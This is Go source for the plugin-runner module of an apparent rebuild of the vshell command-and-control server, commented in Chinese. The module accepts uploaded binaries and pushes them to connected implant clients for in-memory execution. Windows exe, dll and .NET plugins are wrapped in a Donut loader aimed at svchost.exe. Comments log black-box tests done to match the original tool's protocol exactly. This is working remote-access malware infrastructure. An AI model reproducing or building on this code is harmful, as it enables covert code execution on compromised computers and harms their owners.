// Package runner 插件运行模块。
//
// 语义（前端提示原文）：plugins 目录里的文件都算插件，内存加载执行，支持
// exe / net / elf / dll / so / dylib；通过 /runner/upload 上传，
// /runner/list 列出，/runner/runplugin 指定 {id: 客户端ID, pluginName, procArg} 执行。
package runner

import (
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"

	"vshell/rebuild/internal/core"
	"vshell/rebuild/internal/httpx"
	"vshell/rebuild/internal/store"
)

// Module 插件管理。
type Module struct {
	st   *store.Store
	au   *httpx.Auth
	core *core.Manager
	vip  bool
	Dir  string // plugins 目录
}

// New 构造模块。
func New(st *store.Store, au *httpx.Auth, core *core.Manager, dir string, vip bool) *Module {
	return &Module{st: st, au: au, core: core, vip: vip, Dir: dir}
}

// Register 注册路由（注意 /runner/list 是 GET）。
func (m *Module) Register(mux *http.ServeMux) {
	g := m.au.Guard
	mux.HandleFunc("/api/runner/list", g(m.list))
	mux.HandleFunc("/api/runner/upload", g(m.upload))
	mux.HandleFunc("/api/runner/runplugin", g(m.run))
}

type plugin struct {
	Id   int    `json:"id"`
	Name string `json:"name"`
}

func (m *Module) list(w http.ResponseWriter, r *http.Request) {
	entries, err := os.ReadDir(m.Dir)
	if err != nil {
		httpx.Fail(w, fmt.Sprintf("open %s: %v", m.Dir, err))
		return
	}
	names := make([]string, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		names = append(names, e.Name())
	}
	sort.Strings(names)
	// 空目录时官方返回 result: null
	var out []plugin
	for i, n := range names {
		out = append(out, plugin{Id: i, Name: n})
	}
	httpx.OK(w, out)
}

func (m *Module) upload(w http.ResponseWriter, r *http.Request) {
	if err := r.ParseMultipartForm(1 << 30); err != nil {
		httpx.Fail(w, err.Error())
		return
	}
	// 第 126 轮实测（multipart 打官方）：
	//   · 只认字段名正好是 `file` 的**第一个**部件（`File`/`other` → `http: no such file`，
	//     第二个 `file` 部件不保存）；Filename 为空也是 `http: no such file`。
	//   · 落盘名 = `filepath.Base(Filename)`（`a/b.so`→`b.so`、`../e.so`→`e.so`、`a/`→`a`）；
	//     `"."`/`".."` 会让 os.Create 报 `open ./plugins/.: is a directory`。
	//   · 目标路径是 **字符串拼 `Dir + "/" + name`**（不是 filepath.Join）：Join 会把
	//     `./plugins` + `.` 折成 `plugins`，跟官方的 `./plugins/.` 对不上。
	if err := os.MkdirAll(m.Dir, 0o755); err != nil {
		httpx.Fail(w, err.Error())
		return
	}
	f, fh, err := r.FormFile("file")
	if err != nil {
		httpx.Fail(w, err.Error())
		return
	}
	defer f.Close()
	if fh.Filename == "" {
		httpx.Fail(w, http.ErrMissingFile.Error())
		return
	}
	name := filepath.Base(fh.Filename)
	dst, err := os.Create(m.Dir + "/" + name)
	if err != nil {
		httpx.Fail(w, err.Error())
		return
	}
	_, cerr := io.Copy(dst, f)
	cerr2 := dst.Close()
	if cerr == nil {
		cerr = cerr2
	}
	if cerr != nil {
		httpx.Fail(w, cerr.Error())
		return
	}
	// 官方实测：上传成功回的就是 message=success（不是 "upload success"）。
	httpx.OKMsg(w, "success")
}

// run 执行 /api/runner/runplugin。
//
// 对齐官方/参考实现：
//   - vip 校验（未授权回 "Not VIP License"）；
//   - 先查客户端（不存在回 "未找到客户端"），再读插件文件；
//   - 客户端 Tp ∈ {dns,doh,dot,oss} 一律拒绝（固定文案，与文件大小无关）；
//   - Windows 客户端（windows_amd64/windows_386）：只接受 exe/dll/net，服务端把插件
//     封装成 Donut 内存加载载荷（Z1=hex(Donut)，Z2 固定 svchost.exe，.net 时 Z4=true）；
//   - 其它客户端：拒绝 exe/dll/net（"support elf,so,dylib extension"），Z1=hex(原文件)，
//     Z2=插件名，Z4=false。
func (m *Module) run(w http.ResponseWriter, r *http.Request) {
	if !m.vip {
		httpx.Fail(w, "Not VIP License")
		return
	}
	// 第 120 轮实测：精确键 + 原始文本口径（`{"Id":2}` 不认 → 未找到客户端）。
	in := struct {
		Id         int
		PluginName string
		ProcArg    string
	}{
		Id:         httpx.BodyID(r, "id"),
		PluginName: httpx.BodyStr(r, "pluginName"),
		ProcArg:    httpx.BodyStr(r, "procArg"),
	}
	// 顺序与原程序一致（实测）：先查客户端 → 再打开插件文件 → 再校验扩展名 → 最后发给客户端。
	cl, err := m.st.Client(in.Id)
	if err != nil || cl == nil {
		httpx.Fail(w, "未找到客户端")
		return
	}
	// 相对路径参与 Join：`../conf/conf.ini` 会变成 `conf/conf.ini`（错误文案里能看到）。
	p := filepath.Join(m.Dir, in.PluginName)
	data, err := os.ReadFile(p)
	if err != nil {
		httpx.Fail(w, err.Error())
		return
	}
	// 原版检查的是 Client.Tp（不是 OsName）：Tp ∈ {dns,doh,dot,oss} 一律拒绝
	// （错误文案固定，即使文件小于 1MB 也回同一句）。
	switch cl.Tp {
	case "dns", "doh", "dot", "oss":
		httpx.Fail(w, "OSS and DNS only allow plugins smaller than 1MB")
		return
	}
	isWin := cl.OsName == "windows_amd64" || cl.OsName == "windows_386"
	var z1, z2, z4 string
	if isWin {
		ext := strings.ToLower(filepath.Ext(p))
		if ext != ".exe" && ext != ".dll" && ext != ".net" {
			httpx.Fail(w, "windows support exe,net,dll extension")
			return
		}
		arch := "amd64"
		if cl.OsName == "windows_386" {
			arch = "i386"
		}
		payload, perr := buildPluginPayload(pluginKind(in.PluginName), arch, data)
		if perr != nil {
			httpx.Fail(w, perr.Error())
			return
		}
		z1 = hex.EncodeToString(payload)
		z2 = `C:\Windows\System32\svchost.exe`
		if pluginKind(in.PluginName) == "net" {
			z4 = "true"
		} else {
			z4 = "false"
		}
	} else {
		if why := foreignExt(filepath.Ext(p)); why != "" {
			httpx.Fail(w, why)
			return
		}
		z1 = hex.EncodeToString(data)
		z2 = in.PluginName
		z4 = "false"
	}
	body, err := m.core.Request(in.Id, pluginReqPayload(z1, z2, in.ProcArg, z4), nil)
	if err != nil {
		httpx.Fail(w, ErrOffline)
		return
	}
	// 客户端把插件执行结果回在响应正文里（第 132 轮用 fakeclient 逐种 reply + 真
	// amd64 客户端复测官方 8083）：
	//   · 以 `ERROR://` 开头 → code=-1, message=去掉前缀后的原文；
	//   · 其它一律 code=0, message=ok, result=正文原样字符串。
	if t, ok := strings.CutPrefix(string(body), "ERROR://"); ok {
		httpx.Fail(w, t)
		return
	}
	httpx.OK(w, string(body))
}

// foreignExt 返回"该后缀属于别的平台"的错误文案（空串表示放行）。
// 官方文案是固定的 `support elf,so,dylib extension`，跟客户端自报的平台无关。
func foreignExt(ext string) string {
	switch strings.ToLower(strings.TrimPrefix(ext, ".")) {
	case "exe", "dll", "net":
		return "support elf,so,dylib extension"
	}
	return ""
}

// ErrOffline 与 remote 模块同一文案。
const ErrOffline = "connection error"

// pluginReqPayload 构造插件执行请求。抓包实录（capplug.py 打官方 8083）：
//
//	{"ConnType":"v","Host":"v","RemoteAddr":"v","Req":{"Pass":"v","Type":"PluginRun",
//	 "File":null,"Z1":"<载荷字节的 hex>","Z2":"<目标进程/插件名>","Z3":"<procArg>",
//	 "Z4":"true|false","Z5":""},"Option":{"Timeout":5000000000}}
//
// 注意 Type 是 `PluginRun`（不是 plugin）、插件内容走 **Z1 的 hex 字符串**、File 是 null。
func pluginReqPayload(z1, z2, procArg, z4 string) []byte {
	var f struct {
		ConnType   string `json:"ConnType"`
		Host       string `json:"Host"`
		LocalProxy bool   `json:"LocalProxy"`
		RemoteAddr string `json:"RemoteAddr"`
		Req        struct {
			Pass string `json:"Pass"`
			Type string `json:"Type"`
			File []byte `json:"File"`
			Z1   string `json:"Z1"`
			Z2   string `json:"Z2"`
			Z3   string `json:"Z3"`
			Z4   string `json:"Z4"`
			Z5   string `json:"Z5"`
		} `json:"Req"`
		Option struct {
			Timeout int64 `json:"Timeout"`
		} `json:"Option"`
	}
	f.ConnType, f.Host, f.RemoteAddr = "v", "v", "v"
	f.Req.Pass, f.Req.Type = "v", "PluginRun"
	f.Req.File = nil
	f.Req.Z1 = z1
	f.Req.Z2 = z2
	f.Req.Z3 = procArg
	f.Req.Z4 = z4
	f.Option.Timeout = 5e9
	b, _ := json.Marshal(f)
	return b
}
